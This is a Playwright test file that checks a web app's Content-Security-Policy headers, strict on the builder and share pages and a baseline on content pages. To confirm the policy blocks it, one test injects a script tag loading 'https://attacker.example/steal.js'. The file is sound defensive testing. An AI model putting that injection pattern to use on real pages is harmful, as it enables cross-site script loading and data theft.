import { test, expect } from './fixtures/base.js'
import { test as plainTest } from '@playwright/test'
import { ROUTES } from '../src/utils/routes.js'

// 1.7.19: the builder and the share page get the strict policy, content
// pages the baseline that leaves AdSense alone. The preview sends what the
// edge worker sends (both read src/utils/contentSecurityPolicy.js).

test('the builder and the share page allow scripts from this site only', async ({ request }) => {
  for (const path of [ROUTES.builder, ROUTES.shareView]) {
    const policy = (await request.get(path)).headers()['content-security-policy']
    expect(policy, path).toContain("script-src 'self'")
    expect(policy, path).toContain("object-src 'none'")
    expect(policy, path).toContain("frame-ancestors 'none'")
  }
})

test('content pages keep the baseline without limiting scripts', async ({ request }) => {
  for (const path of [ROUTES.landing, ROUTES.freeTemplates, '/no-such-page']) {
    const policy = (await request.get(path)).headers()['content-security-policy']
    expect(policy, path).toContain("object-src 'none'")
    expect(policy, path).not.toContain('script-src')
  }
})

// The plain Playwright test: base.js fails any test that trips the policy,
// and this one trips it on purpose.
plainTest('the builder blocks a script from another site', async ({ page }) => {
  await page.goto(ROUTES.builder)
  const blocked = await page.evaluate(() => new Promise((resolve) => {
    document.addEventListener('securitypolicyviolation', (event) => resolve(event.effectiveDirective), { once: true })
    const script = document.createElement('script')
    script.src = 'https://attacker.example/steal.js'
    document.head.append(script)
  }))
  expect(blocked).toBe('script-src-elem')
})
